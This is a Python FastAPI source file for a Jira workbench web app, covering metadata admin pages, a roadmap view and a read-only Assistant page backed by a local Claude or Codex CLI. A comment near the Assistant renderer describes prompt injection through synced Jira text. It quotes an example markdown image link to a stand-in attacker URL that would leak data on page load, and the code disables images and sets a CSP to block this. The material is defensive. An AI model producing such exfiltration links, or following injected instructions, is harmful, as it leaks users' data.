    summary = f"{key} — new {draft.get('project')} issue: {fields.get('summary') or ''}"
    return f"""<details class="local-diff draft" open><summary>{html.escape(summary)}</summary>
      <table class="draft-fields">{"".join(rows)}</table>
      {description_html}
      <form method="post" action="/items/drafts/{html.escape(key)}/discard"
        onsubmit="return confirm('Discard draft {html.escape(key)}?')">
        <input type="hidden" name="return_to" value="{html.escape(return_to)}">
        <button type="submit" class="btn">Discard draft</button>
      </form>
    </details>"""


def _boards_rows(boards: list[dict[str, Any]]) -> str:
    # Boards have no "supported" key -- metadata.py's refresh_boards_api
    # stores an `unsupportedReason` string instead (None/absent means
    # supported). "Supported" here is a jira-wb concept, not a Jira one: it
    # means jira-wb's own JQL compiler (compile_jql) could translate this
    # board's saved filter into a local predicate it can evaluate offline
    # (see matches_board) -- e.g. a board whose JQL uses `IN`/`NOT IN`/
    # `Sprint`, which compile_jql doesn't handle, shows "No" here even
    # though the board itself works fine in real Jira. The generic name/id
    # column renderer used for versions/components can't derive Yes/No
    # from that, so boards get their own renderer -- also surfaces the
    # board's real JQL directly, straight from its saved Jira filter.
    head = '<th>Name</th><th>ID</th><th>Type</th><th title="Whether jira-wb\'s own JQL parser could translate this board\'s filter into a local predicate -- unrelated to whether the board works in Jira itself">Supported</th><th>JQL / reason</th>'
    body_rows = []
    for board in boards:
        reason = board.get("unsupportedReason")
        jql = board.get("jql")
        supported = "No" if reason else "Yes"
        # Always show the real JQL alongside the reason (when there is one)
        # so "unsupported" is verifiable at a glance against the actual
        # filter, not just the reason text on its own.
        if reason and jql:
            detail = f"{reason} (jql: {jql})"
        elif reason:
            detail = str(reason)
        else:
            detail = str(jql or "")
        detail = html.escape(detail)
        body_rows.append(
            "<tr>"
            f"<td>{html.escape(str(board.get('name', '')))}</td>"
            f"<td>{html.escape(str(board.get('id', '')))}</td>"
            f"<td>{html.escape(str(board.get('type', '')))}</td>"
            f"<td>{supported}</td>"
            f"<td><code>{detail}</code></td>"
            "</tr>"
        )
    return f'<table class="meta-table"><thead><tr>{head}</tr></thead><tbody>{"".join(body_rows)}</tbody></table>'


def _generic_rows(items: list[dict[str, Any]], columns: list[str]) -> str:
    head = "".join(f"<th>{html.escape(c)}</th>" for c in columns)
    body_rows = []
    for item in items:
        cells = "".join(f"<td>{html.escape(str(item.get(c, '')))}</td>" for c in columns)
        body_rows.append(f"<tr>{cells}</tr>")
    return f'<table class="meta-table"><thead><tr>{head}</tr></thead><tbody>{"".join(body_rows)}</tbody></table>'


def _filter_by_name(
    items: list[dict[str, Any]], q: str | None, name_fn: Any = None
) -> list[dict[str, Any]]:
    """Versions/components/boards can run into the hundreds for an active
    project -- a simple case-insensitive substring match on each item's
    display name lets a large list be narrowed down without needing a real
    search index. `name_fn` defaults to the plain "name" key (versions and
    boards both always have one); components need metadata.py's own
    `component_name` instead, since a component's name can live under
    "name", "component", or "value" depending on where it was loaded from
    (manifest usage summary vs. a custom field's option cache)."""
    if not q:
        return items
    needle = q.strip().lower()
    if not needle:
        return items
    get_name = name_fn or (lambda item: str(item.get("name") or ""))
    return [item for item in items if needle in get_name(item).lower()]


def _components_rows(components: list[dict[str, Any]], project: str, archived_names: set[str]) -> str:
    # Unlike versions/boards, a component dict's shape depends on where it
    # was loaded from: a manifest usage summary uses "component"/"count",
    # while a custom field's option cache (or the native Jira components
    # API) uses "name"/"id"/"active"/"total" -- component_name() and the
    # total/count fallback below normalize across both rather than
    # rendering blank cells for whichever shape wasn't used this time.
    #
    # "Archived" here is jira-wb's own local annotation (see
    # metadata.set_component_archived), not a Jira-sourced field like a
    # version's -- archived_names is looked up once by the caller rather
    # than read from the component dict itself. Archived components stay
    # listed (per the "manage them here" decision) rather than disappearing
    # from this admin page the way they do from the Items list/assignment
    # dropdowns.
    head = "<th>Name</th><th>ID</th><th>Active</th><th>Total</th><th>Archived</th><th>Actions</th>"
    body_rows = []
    for component in components:
        name = component_name(component)
        is_archived = name.strip().lower() in archived_names
        total = component.get("total")
        if total is None:
            total = component.get("count")
        active = component.get("active")
        project_field = f'<input type="hidden" name="project" value="{html.escape(project)}">'
        name_field = f'<input type="hidden" name="name" value="{html.escape(name)}">'
        actions = f"""
        <form method="post" action="/meta/components/archive" style="display:inline-block">
          {project_field}{name_field}
          <input type="hidden" name="archived" value="{"0" if is_archived else "1"}">
          <button type="submit">{"Unarchive" if is_archived else "Archive"}</button>
        </form>
        """
        body_rows.append(
            "<tr>"
            f"<td>{html.escape(name)}</td>"
            f"<td>{html.escape(str(component.get('id') or ''))}</td>"
            f"<td>{html.escape(str(active)) if active is not None else ''}</td>"
            f"<td>{html.escape(str(total)) if total is not None else ''}</td>"
            f"<td>{'Archived' if is_archived else ''}</td>"
            f"<td>{actions}</td>"
            "</tr>"
        )
    return f'<table class="meta-table"><thead><tr>{head}</tr></thead><tbody>{"".join(body_rows)}</tbody></table>'


def _confirm_handler(message: str) -> str:
    # Attribute escaping alone does not escape JavaScript strings: browsers
    # decode entities before compiling event handlers.
    return html.escape(f"return confirm({json.dumps(message)})", quote=True)


def _versions_rows(versions: list[dict[str, Any]], project: str) -> str:
    head = "<th>Name</th><th>ID</th><th>Released</th><th>Archived</th><th>Actions</th>"
    body_rows = []
    for version in versions:
        identifier = html.escape(version_identifier(version))
        name = html.escape(str(version.get("name", "")))
        project_field = f'<input type="hidden" name="project" value="{html.escape(project)}">'
        identifier_field = f'<input type="hidden" name="identifier" value="{identifier}">'
        actions = f"""
        <form method="post" action="/meta/versions/rename" style="display:inline-block">
          {project_field}{identifier_field}
          <input type="text" name="new_name" placeholder="New name" size="14">
          <button type="submit">Rename</button>
        </form>
        <form method="post" action="/meta/versions/release" style="display:inline-block">
          {project_field}{identifier_field}
          <button type="submit">Release</button>
        </form>
        <form method="post" action="/meta/versions/archive" style="display:inline-block">
          {project_field}{identifier_field}
          <button type="submit">Archive</button>
        </form>
        <form method="post" action="/meta/versions/delete" style="display:inline-block"
          onsubmit="{_confirm_handler("Delete version " + str(version.get("name", "")) + "? This cannot be undone.")}">
          {project_field}{identifier_field}
          <button type="submit">Delete</button>
        </form>
        """
        body_rows.append(
            "<tr>"
            f"<td>{name}</td>"
            f"<td>{identifier}</td>"
            f"<td>{html.escape(str(version.get('released', '')))}</td>"
            f"<td>{html.escape(str(is_archived_version(version)))}</td>"
            f"<td>{actions}</td>"
            "</tr>"
        )
    return f'<table class="meta-table"><thead><tr>{head}</tr></thead><tbody>{"".join(body_rows)}</tbody></table>'


def _add_version_form(project: str) -> str:
    return f"""
    <form method="post" action="/meta/versions/add" class="filters">
      <input type="hidden" name="project" value="{html.escape(project)}">
      <input type="text" name="name" placeholder="New version name">
      <button type="submit">Add version</button>
    </form>
    """


def _add_component_form(project: str, component_field: str | None) -> str:
    if component_field and component_field != "components":
        return f"""
        <form method="post" action="/meta/components/add-option" class="filters">
          <input type="hidden" name="project" value="{html.escape(project)}">
          <input type="text" name="name" placeholder="New component option name">
          <input type="text" name="context_id" placeholder="Context id (if required)">
          <button type="submit">Add option</button>
        </form>
        """
    return f"""
    <form method="post" action="/meta/components/add" class="filters">
      <input type="hidden" name="project" value="{html.escape(project)}">
      <input type="text" name="name" placeholder="New component name">
      <button type="submit">Add component</button>
    </form>
    """


def _boards_rows_with_actions(boards: list[dict[str, Any]], project: str) -> str:
    head = (
        '<th>Name</th><th>ID</th><th>Type</th><th>Kind</th><th>Active in picker</th>'
        '<th>Supported</th><th>JQL / reason</th><th>Actions</th>'
    )
    body_rows = []
    for board in boards:
        kind = str(board.get("kind") or "jira")
        identifier = str(board.get("name")) if kind == "local" else str(board.get("id") or "")
        active = bool(board.get("active", True))
        reason = board.get("unsupportedReason")
        jql = board.get("jql")
        supported = "-" if kind == "local" else ("No" if reason else "Yes")
        if reason and jql:
            detail = f"{reason} (jql: {jql})"
        elif reason:
            detail = str(reason)
        else:
            detail = str(jql or "")
        toggle_label = "Disable" if active else "Enable"
        toggle_form = f"""
        <form method="post" action="/meta/boards/toggle-active" style="display:inline-block">
          <input type="hidden" name="project" value="{html.escape(project)}">
          <input type="hidden" name="kind" value="{html.escape(kind)}">
          <input type="hidden" name="identifier" value="{html.escape(identifier)}">
          <input type="hidden" name="active" value="{"0" if active else "1"}">
          <button type="submit">{toggle_label}</button>
        </form>
        """
        delete_form = ""
        if kind == "local":
            delete_form = f"""
            <form method="post" action="/meta/boards/delete" style="display:inline-block"
              onsubmit="{_confirm_handler("Delete local board " + identifier + "?")}">
              <input type="hidden" name="project" value="{html.escape(project)}">
              <input type="hidden" name="name" value="{html.escape(identifier)}">
              <button type="submit">Delete</button>
            </form>
            """
        body_rows.append(
            "<tr>"
            f"<td>{html.escape(str(board.get('name', '')))}</td>"
            f"<td>{html.escape(str(board.get('id', '')))}</td>"
            f"<td>{html.escape(str(board.get('type', '')))}</td>"
            f"<td>{html.escape(kind)}</td>"
            f"<td>{'Yes' if active else 'No'}</td>"
            f"<td>{supported}</td>"
            f"<td><code>{html.escape(detail)}</code></td>"
            f"<td>{toggle_form}{delete_form}</td>"
            "</tr>"
        )
    return f'<table class="meta-table"><thead><tr>{head}</tr></thead><tbody>{"".join(body_rows)}</tbody></table>'


def _add_local_board_form(project: str) -> str:
    return f"""
    <form method="post" action="/meta/boards/add" class="filters">
      <input type="hidden" name="project" value="{html.escape(project)}">
      <input type="text" name="name" placeholder="Board name" required>
      <input type="text" name="board_project" placeholder="Project filter (comma-separated)" value="{html.escape(project)}">
      <input type="text" name="status" placeholder="Status filter (comma-separated)">
      <input type="text" name="component" placeholder="Component filter (comma-separated)">
      <input type="text" name="assignee" placeholder="Assignee filter (comma-separated)">
      <input type="text" name="fix_version" placeholder="Fix version filter (comma-separated)">
      <input type="text" name="pattern" placeholder="Text pattern (regex)">
      <button type="submit">Add local board</button>
    </form>
    """


def _labels_rows(counts: list[tuple[str, int]], project: str) -> str:
    head = "<th>Label</th><th>Count</th><th>Actions</th>"
    body_rows = []
    for label, count in counts:
        escaped_label = html.escape(label)
        project_field = f'<input type="hidden" name="project" value="{html.escape(project)}">'
        label_field = f'<input type="hidden" name="label" value="{escaped_label}">'
        actions = f"""
        <form method="post" action="/meta/labels/rename" style="display:inline-block">
          {project_field}{label_field}
          <input type="text" name="new_name" placeholder="New name" size="14">
          <button type="submit">Rename</button>
        </form>
        <form method="post" action="/meta/labels/delete" style="display:inline-block"
          onsubmit="{_confirm_handler(f"Delete label {label} from {count} issue(s) and push them now?")}">
          {project_field}{label_field}
          <button type="submit">Delete</button>
        </form>
        """
        body_rows.append(f"<tr><td>{escaped_label}</td><td>{count}</td><td>{actions}</td></tr>")
    return f'<table class="meta-table"><thead><tr>{head}</tr></thead><tbody>{"".join(body_rows)}</tbody></table>'


def _label_bulk_edit_flash(result: LabelBulkEditResult, action_desc: str) -> tuple[str, str]:
    if not result.affected_keys:
        if result.skipped_read_only_keys:
            return "no issues to update -- all matches are in read-only projects", "error"
        return "no issues currently have that label", "error"
    if result.push_error:
        return (
            f"{action_desc} locally on {len(result.affected_keys)} issue(s), but could not push: {result.push_error}",
            "error",
        )
    push = result.push_result
    summary = (
        f"{action_desc} and pushed {push.pushed} issue(s)"
        if push is not None
        else f"{action_desc} on {len(result.affected_keys)} issue(s)"
    )
    if push is not None and (push.blocked or push.failed):
        summary += f" (blocked={push.blocked} failed={push.failed})"
        return summary, "error"
    return summary, "success"


META_SECTIONS: tuple[tuple[str, str], ...] = (
    ("versions", "Versions"),
    ("components", "Components"),
    ("boards", "Boards"),
    ("labels", "Labels"),
)

# Versions/Components/Labels all currently render via Jira-specific data
# paths for the FRESHDESK pseudo-project: Versions/Components have no
# Freshdesk equivalent at all (meta_versions_data/meta_components_data
# fetch real Jira version/component objects, always empty for it); Labels
# is worse than merely empty -- meta_labels_page filters
# load_manifest_items, which is Jira-only (see the "Freshdesk as a second
# source" plan's own key finding), so it would silently claim "no labels
# found" even though Freshdesk tickets' tags really are mapped to labels
# elsewhere. Boards is the one section already genuinely correct for it
# (local boards, see the "Local boards for Freshdesk" plan). Rather than
# show three sections that are empty-at-best and misleading-at-worst, Meta
# only ever offers Boards for this pseudo-project.
_FRESHDESK_META_SECTIONS = frozenset({"boards"})


def _meta_sections_for(project: str | None) -> tuple[tuple[str, str], ...]:
    if project == "FRESHDESK":
        return tuple((key, label) for key, label in META_SECTIONS if key in _FRESHDESK_META_SECTIONS)
    return META_SECTIONS


def _default_meta_section(project: str | None) -> str:
    sections = _meta_sections_for(project)
    return sections[0][0] if sections else "versions"


def _meta_sidebar(projects: list[str], project: str | None, section: str | None) -> str:
    """The Meta area's own two-tier nav, distinct from the Items page's
    Board/Scope controls: a "Projects" list (so Meta always starts from
    "which project", per the user's own framing) and, once a project is
    picked, a second "Sections" list (Versions/Components/Boards) -- kept
    as two separate <nav> blocks rather than folding everything onto one
    page, since versions/components/boards for a real project can each run
    long enough that showing all three at once just becomes noise."""
    def project_link(key: str) -> str:
        css_class = ' class="active"' if key == project else ""
        # Stay on the current section when it applies to the target
        # project too (e.g. switching SAT -> PLAT while on Boards); fall
        # back to that project's own default otherwise, so switching to
        # FRESHDESK while on Versions/Components/Labels lands on Boards
        # instead of a hidden-from-nav-but-still-reachable empty page.
        target_section = section if section in dict(_meta_sections_for(key)) else _default_meta_section(key)
        href = f"/meta/{target_section}?{urlencode({'project': key})}"
        return f'<a href="{href}"{css_class}>{html.escape(key)}</a>'

    projects_nav = f"""
    <div class="sidebar-section"><label>Projects</label></div>
    <nav class="sidebar-nav">
      {"".join(project_link(p) for p in projects) or "<p>No projects configured.</p>"}
    </nav>
    """

    if not project:
        return projects_nav

    def section_link(key: str, label: str) -> str:
        css_class = ' class="active"' if key == section else ""
        href = f"/meta/{key}?{urlencode({'project': project})}"
        return f'<a href="{href}"{css_class}>{label}</a>'

    sections_nav = f"""
    <div class="sidebar-section"><label>{html.escape(project)}</label></div>
    <nav class="sidebar-nav">
      {"".join(section_link(key, label) for key, label in _meta_sections_for(project))}
    </nav>
    """
    return projects_nav + sections_nav


def render_meta_projects_page(projects: list[str], section: str | None = None) -> str:
    # When landing here from a specific section's own route (e.g. someone
    # visited /meta/versions with no ?project= yet), a project that
    # doesn't support that section (FRESHDESK, for versions/components/
    # labels) is left off the list entirely rather than offered as a link
    # to its own hidden-from-nav empty page.
    links = "".join(
        f'<li><a href="/meta/{section or _default_meta_section(p)}?{urlencode({"project": p})}">{html.escape(p)}</a></li>'
        for p in projects
        if section is None or section in dict(_meta_sections_for(p))
    )
    body = f"""
    <header><h1>Meta</h1></header>
    {f"<ul>{links}</ul>" if links else "<p>No projects configured -- add one to config.toml.</p>"}
    """
    return page(body, title="Meta - Jira Workbench", sidebar_extra=_meta_sidebar(projects, None, section), active_nav="meta")


def render_meta_section_page(
    section: str,
    project: str,
    projects: list[str],
    table_html: str,
    q: str | None,
    empty_message: str,
    *,
    write_forms_html: str = "",
    extra_filter_html: str = "",
    flash: str | None = None,
    flash_kind: str | None = None,
) -> str:
    title = dict(META_SECTIONS).get(section, section.title())
    q_value = html.escape(q or "")
    flash_banner = ""
    if flash:
        kind = flash_kind or "success"
        flash_banner = f'<p class="flash flash-{html.escape(kind)}">{html.escape(flash)}</p>'
    body = f"""
    <header>
      <h1>{html.escape(project)} &middot; {html.escape(title)}</h1>
      {flash_banner}
      <form method="get" class="filters">
        <input type="hidden" name="project" value="{html.escape(project)}">
        <input name="q" value="{q_value}" placeholder="Filter by name">
        {extra_filter_html}
        <button type="submit">Filter</button>
      </form>
      {write_forms_html}
    </header>
    {table_html or f"<p>{html.escape(empty_message)}</p>"}
    """
    return page(
        body,
        title=f"{title} - Jira Workbench",
        sidebar_extra=_meta_sidebar(projects, project, section),
        active_nav="meta",
        form_wrapped=False,
    )


# Claude/Codex answers are always Markdown-formatted prose (headers via
# bold, bullet lists, horizontal rules, code spans) -- rendering them as
# plain html.escape()'d text collapses all of that into one unreadable
# run-on line, since HTML ignores source newlines. html=False keeps this
# safe against an answer that happens to contain something that looks
# like a raw HTML/script tag (unlikely from a local CLI's own output, but
# this still renders straight into a browser) -- such text is escaped and
# shown literally instead of being interpreted as markup.
#
# Images are disabled too: the answer is untrusted (the engine reads
# synced Jira text, which can carry a prompt injection), and an
# ![x](https://attacker/?d=...) image would make the browser fetch an
# attacker URL with no click at all. With the rule off, that syntax renders
# as a plain "!" plus an ordinary link the user has to choose to follow.
# ASSISTANT_PAGE_CSP backs this up at the browser level.
_ANSWER_MARKDOWN = MarkdownIt("commonmark", {"html": False}).disable("image")

# Sent only with the Assistant page: it has no images of its own, so it can
# refuse every non-same-origin image. Not applied site-wide because other
# pages show assignee avatars served from Jira's own avatar hosts.
ASSISTANT_PAGE_CSP = "img-src 'self'"


def _render_assistant_answer(text: str) -> str:
    return _ANSWER_MARKDOWN.render(text)


def _assistant_conversations_path(jira_dir: Path) -> Path:
    return jira_dir / "assistant_conversations.json"


def _load_assistant_conversations(jira_dir: Path) -> dict[str, dict[str, Any]]:
    """Restores completed conversations from the last time this process
    (or a previous one) wrote them -- see _save_assistant_conversations.
    Only the settled fields are ever persisted (engine/turns/
    engine_session_id); "status" always comes back "done" and "steps"/
    "error" always come back empty -- a conversation that was still
    "running" when the server stopped has nothing meaningful to resume
    (its subprocess is gone), so it's simply not there to load: the
    background thread only ever persists a conversation once its current
    turn has actually finished."""
    path = _assistant_conversations_path(jira_dir)
    if not path.exists():
        return {}
    try:
        raw = read_json(path)
    except json.JSONDecodeError:
        return {}
    if not isinstance(raw, dict):
        return {}
    restored: dict[str, dict[str, Any]] = {}
    for conversation_id, value in raw.items():
        if not isinstance(value, dict) or not isinstance(value.get("turns"), list):
            continue
        restored[conversation_id] = {
            "engine": value.get("engine"),
            "status": "done",
            "steps": [],
            "turns": value["turns"],
            "engine_session_id": value.get("engine_session_id"),
            "error": None,
        }
    return restored


def _save_assistant_conversations(
    jira_dir: Path, conversations: dict[str, dict[str, Any]], lock: threading.Lock
) -> None:
    # Rewrites the whole (small -- this is exploratory Q&A history, not a
    # growing production dataset) file each time. Only the settled fields
    # are written -- see _load_assistant_conversations' own docstring for
    # why "status"/"steps"/"error" are deliberately left out.
    #
    # `lock` is the same lock post_assistant holds while inserting a new
    # conversation: several background threads can finish at once, and a
    # request thread can insert while one of them saves, so the snapshot
    # (iterating the shared dict) and the write are both done under it.
    with lock:
        persisted = {
            conversation_id: {
                "engine": value["engine"],
                "turns": value["turns"],
                "engine_session_id": value.get("engine_session_id"),
            }
            for conversation_id, value in conversations.items()
        }
        _write_json_atomically(_assistant_conversations_path(jira_dir), persisted)


def _write_json_atomically(path: Path, value: Any) -> None:
    # Writes to a temp file in the same directory and os.replace()s it
    # over the target, so a failed or interrupted write leaves the previous
    # file intact instead of a truncated one. Kept local to the assistant
    # history: sync.write_json's own (non-atomic) behaviour is tracked
    # separately.
    path.parent.mkdir(parents=True, exist_ok=True)
    fd, tmp_name = tempfile.mkstemp(dir=path.parent, prefix=f".{path.name}.", suffix=".tmp")
    try:
        with os.fdopen(fd, "w", encoding="utf-8") as handle:
            handle.write(json.dumps(value, indent=2, sort_keys=True) + "\n")
        os.replace(tmp_name, path)
    except BaseException:
        with contextlib.suppress(OSError):
            os.unlink(tmp_name)
        raise


def _assistant_poll_script(conversation_id: str) -> str:
    # A self-rescheduling fetch() loop, same idiom as this app's other
    # inline scripts (e.g. PUSH_PENDING_SCRIPT) -- polls every ~1s while a
    # turn is running, then does one full reload once it's done rather
    # than building separate client-side logic to render the finished
    # answer (the normal server-rendered "done" branch below already does
    # that). json.dumps, not manual escaping, for a safe JS string literal.
    return f"""
    <script>
    (function () {{
      var conversationId = {json.dumps(conversation_id)};
      function poll() {{
        fetch('/assistant/poll?conversation=' + encodeURIComponent(conversationId))
          .then(function (r) {{ return r.json(); }})
          .then(function (data) {{
            var list = document.getElementById('assistant-steps');
            if (list) {{
              list.innerHTML = '';
              (data.steps || []).forEach(function (step) {{
                var li = document.createElement('li');
                li.textContent = step;
                list.appendChild(li);
              }});
            }}
            if (data.status === 'done') {{
              window.location.reload();
            }} else {{
              setTimeout(poll, 1000);
            }}
          }});
      }}
      poll();
    }})();
    </script>
    """


ROADMAP_STYLE = """
<style>
  .roadmap-version-picker { position: relative; }
  .roadmap-version-picker summary { cursor: pointer; }
  .roadmap-version-picker fieldset { position: absolute; z-index: 2; background: Canvas;
    min-width: 260px; max-width: 80vw; max-height: 55vh; overflow: auto; padding: 12px; }
  .roadmap-version-picker label { display: block; padding: 4px 0; }
  .roadmap-version-values { font-size: .8em; opacity: .8; }
  .roadmap-controls { display: flex; gap: 12px; align-items: center; flex-wrap: wrap; }
  .roadmap-tree, .roadmap-tree ul { list-style: none; margin: 0; padding-left: 0; }
  .roadmap-parents { padding: 8px 0 0 3.2em; font-size: .8em; opacity: .7; }
  .roadmap-tree > li { border-bottom: 1px solid #8882; }
  .roadmap-row { display: flex; gap: 8px; align-items: center; padding: 3px 0; flex-wrap: wrap; }
  .roadmap-pos { min-width: 2.2em; text-align: right; font-variant-numeric: tabular-nums; font-weight: 600; }
  .roadmap-context .roadmap-summary, .roadmap-done .roadmap-summary { opacity: .55; }
  .roadmap-done .roadmap-summary { text-decoration: line-through; }
  .roadmap-status { font-size: .8em; padding: 1px 6px; border-radius: 3px; background: #8882; }
  .roadmap-status.cat-indeterminate { background: #3b82f633; }
  .roadmap-status.cat-done { background: #22c55e33; }
  .roadmap-blocked { font-size: .8em; color: #dc2626; }
  .roadmap-cycle { font-size: .8em; color: #d97706; }
</style>
"""


def _roadmap_node_html(node: RoadmapNode, parents: list[RoadmapNode] | None = None) -> str:
    item = node.item
    key = node.key
    classes = ["roadmap-row"]
    if node.context:
        classes.append("roadmap-context")
    if item.get("statusCategory") == "done":
        classes.append("roadmap-done")
    position = f"{node.position}." if node.position is not None else ""
    status = display_name(item.get("status"))
    status_html = (
        f'<span class="roadmap-status cat-{html.escape(str(item.get("statusCategory") or "todo"))}">'
        f"{html.escape(status)}</span>"
        if status
        else ""
    )
    assignee = display_name(item.get("assignee"))
    assignee_html = _avatar_span(assignee, str(item.get("assigneeAvatarUrl") or "")) if not node.context else ""
    versions = item_versions(item)
    versions_html = (
        f'<span class="roadmap-version-values">Versions: {html.escape(", ".join(versions))}</span>'
        if versions else ""
    )
    blocked_html = ""
    if node.blockers:
        links = ", ".join(
            f'<a href="/items/{quote(b.key)}" title="{html.escape(b.summary or "not synced locally")}">'
            f"{html.escape(b.key)}</a>" + ("" if b.status else " (not synced)")
            for b in node.blockers
        )
        blocked_html = f'<span class="roadmap-blocked">blocked by {links}</span>'
    cycle_html = (
        '<span class="roadmap-cycle" title="Conflicting blocker or version order: placed by rank">&#8635; cycle</span>'
        if node.in_cycle
        else ""
    )
    context_note = ' <span class="roadmap-cycle" style="color: inherit; opacity: .6">(not on this roadmap)</span>'
    row = (
        f'<div class="{" ".join(classes)}">'
        f'<span class="roadmap-pos">{position}</span>'
        f"{_type_icon_cell(display_name(item.get('type')))}"
        f'<a href="/items/{quote(key)}">{html.escape(key)}</a>'
        f'<span class="roadmap-summary">{html.escape(display_name(item.get("summary")))}</span>'
        f"{status_html}{assignee_html}{versions_html}{blocked_html}{cycle_html}"
        f"{context_note if node.context else ''}"
        "</div>"
    )
    context = ""
    if parents:
        context = '<div class="roadmap-parents">' + " / ".join(
            f'<span class="{"roadmap-context" if parent.context else ""}">'
            f'<a href="/items/{quote(parent.key, safe="")}">{html.escape(parent.key)}</a> '
            f'{html.escape(display_name(parent.item.get("summary")))}'
            f'{context_note if parent.context else ""}</span>'
            for parent in parents
        ) + "</div>"
    return f"<li>{context}{row}</li>"


def render_roadmap_page(
    boards: list[dict[str, Any]],
    board: str | None,
    roadmap: Roadmap | None,
    *,
    include_done: bool,
    message: str | None = None,
    warning: str | None = None,
    version_choices: list[str] | None = None,
    selected_versions: list[str] | None = None,
) -> str:
    """Read-only: the selected board's issues in the order to work on
    them (see roadmap.build_roadmap), with parent context on each task."""
    names = [str(entry["name"]) for entry in boards]
    board_options = "".join(
        f'<option value="{html.escape(str(entry["id"]))}"'
        f'{" selected" if str(entry["id"]) == board else ""}>'
        f'{html.escape(str(entry["name"]))}'
        f'{" (#" + html.escape(str(entry["id"])) + ")" if names.count(str(entry["name"])) > 1 else ""}</option>'
        for entry in boards
    )
    selected_versions = selected_versions or []
    choices = sorted(set(version_choices or []), key=str.casefold)
    selected_names = {name.casefold() for name in selected_versions}
    version_checks = "".join(
        f'<label><input type="checkbox" name="fixVersion" value="{html.escape(name)}"'
        f'{" checked" if name.casefold() in selected_names else ""}> '
        f'{html.escape("No version" if name == VIRTUAL_NONE else name)}</label>'
        for name in choices
    )
    clear_params = {"board": board} if board else {}
    if include_done:
        clear_params["done"] = "1"
    clear_url = "/roadmap" + ("?" + urlencode(clear_params) if clear_params else "")
    version_summary = f"Versions: {len(selected_versions)} selected" if selected_versions else "Versions: All"
    versions_control = (
        '<details class="roadmap-version-picker">'
        f'<summary>{html.escape(version_summary)}</summary>'
        '<fieldset><legend>Select one or more versions</legend>'
        f'{version_checks or "<p>No cached versions on this board.</p>"}'
        '<button type="submit">Apply versions</button> '
        f'<a href="{html.escape(clear_url)}">All versions</a></fieldset></details>'
    )
    controls = (
        '<div class="roadmap-controls">'
        f'{versions_control}'
        f'<label>Board <select name="board" onchange="this.form.submit()">{board_options}</select></label>'
        '<label><input type="checkbox" name="done" value="1" onchange="this.form.submit()"'
        f'{" checked" if include_done else ""}> Show done</label>'
        "</div>"
    )
    if message:
        content = f"<p>{html.escape(message)}</p>"
    elif roadmap is None or not roadmap.count:
        state = "tasks" if include_done else "open tasks"
        scope = " match the selected versions on this board" if selected_versions else " on this board in the local cache"
        content = f"<p>No {state}{scope}.</p>"
    else:
        content = (
            f'<p style="opacity: .7">{roadmap.count} issue{"" if roadmap.count == 1 else "s"} in work order: '
            "Earlier numeric versions first within each prefix, with open blockers before their dependents; "
            "Jira board rank breaks ties. Conflicting constraints are flagged as cycles.</p>"
            f'<ul class="roadmap-tree">{"".join(_roadmap_node_html(node, parents) for parents, node in ordered_work(roadmap))}</ul>'
        )
    body = f"""
    {ROADMAP_STYLE}
    <header><h1>Roadmap</h1>{controls if boards else ""}</header>
    {f'<p role="status">{html.escape(warning)}</p>' if warning else ""}
    {content}
    """
    return page(body, title="Roadmap - Jira Workbench", active_nav="roadmap")


def render_assistant_page(
    conversation_id: str | None,
    conversation: dict[str, Any] | None,
    *,
    flash: str | None = None,
    flash_kind: str | None = None,
) -> str:
    """Ask Claude/Codex about the locally synced data -- see the "Ask
    Claude/Codex about your local data" and "Show live progress on the
    Assistant page" plans. Read-only: this page only ever renders a
    question box and past turns, never an edit control."""
    running = bool(conversation) and conversation["status"] == "running"
    selected_engine = conversation["engine"] if conversation else ASSISTANT_ENGINES[0]
    engine_options = "".join(
        f'<option value="{html.escape(engine)}"{" selected" if engine == selected_engine else ""}>'
        f"{html.escape(engine.capitalize())}</option>"
        for engine in ASSISTANT_ENGINES
    )
    turns_html = ""
    new_conversation_link = ""
    if conversation:
        turns_html = "".join(
            f'<div class="assistant-turn"><p><strong>You:</strong> {html.escape(turn["question"])}</p>'
            f'<p><strong>{html.escape(conversation["engine"].capitalize())}:</strong></p>'
            f'<div class="assistant-answer">{_render_assistant_answer(turn["answer"])}</div></div>'
            for turn in conversation["turns"]
        )
        new_conversation_link = '<p><a href="/assistant">Start a new conversation</a></p>'

    flash_banner = ""
    error = conversation.get("error") if conversation else None
    if error or flash:
        kind = "error" if error else (flash_kind or "error")
        flash_banner = f'<p class="flash flash-{html.escape(kind)}">{html.escape(error or flash)}</p>'

    conversation_field = (
        f'<input type="hidden" name="conversation" value="{html.escape(conversation_id)}">' if conversation_id else ""
    )

    running_html = ""
    poll_script = ""
    ask_form_html = ""
    if running:
        running_html = f"""
        <p><em>Asking {html.escape(conversation["engine"].capitalize())}… this can take a minute.</em></p>
        <ul id="assistant-steps"></ul>
        """
        poll_script = _assistant_poll_script(conversation_id)
    else:
        ask_form_html = f"""
        <form method="post" action="/assistant">
          {conversation_field}
          <div class="detail-field">
            <label>Engine</label>
            <select name="engine">{engine_options}</select>
          </div>
          <div class="detail-field-full">
            <label>Question</label>
            <textarea name="question" rows="4" required
              placeholder="Ask about your locally synced Jira/Freshdesk data..."></textarea>
          </div>
          <button type="submit">Ask</button>
        </form>
        """

    body = f"""
    <header>
      <p><a href="/">Back to items</a></p>
      <h1>Assistant</h1>
      {flash_banner}
      <p><em>Read-only -- asks the chosen local CLI (already logged in on this machine) to look at
      your synced Jira/Freshdesk data and answer; it can never edit anything.</em></p>
      {new_conversation_link}
    </header>
    {turns_html}
    {running_html}
    {ask_form_html}
    {poll_script}
    """
    return page(body, title="Assistant - Jira Workbench", active_nav="assistant", form_wrapped=False)


STATUS_SYNC_WAIT_SECONDS = 5.0


async def _status_sync_retry_page(request: Request) -> HTMLResponse:
    """Preserve a status submission for explicit retry, without changing cache."""
    submitted = await request.form()
    inputs = "".join(
        f'<input type="hidden" name="{name}" value="{html.escape(value, quote=True)}">'
        for name in ("status", "resolution", "return_to")
        if isinstance(value := submitted.get(name), str)
    )
    body = f"""<h1>Status not saved yet</h1>
      <p role="alert">A sync or another cache update is still running. Your status and resolution have not been saved.</p>
      <p>Your selections are kept below. Retry after the sync finishes.</p>
      <form method="post" action="{html.escape(request.url.path, quote=True)}">
        {inputs}
        <button type="submit">Retry saving status and resolution</button>
      </form>
      <p><a href="/">Back to items</a></p>"""
    return HTMLResponse(
        page(body, title="Status save waiting - Jira Workbench", form_wrapped=False),
        status_code=503, headers={"Retry-After": "2"},
    )


def create_app(
    jira_dir: Path,
    config: WorkbenchConfig,
    config_path: Path | None = None,
    *,
    background_sync: Any | None = None,
) -> FastAPI:
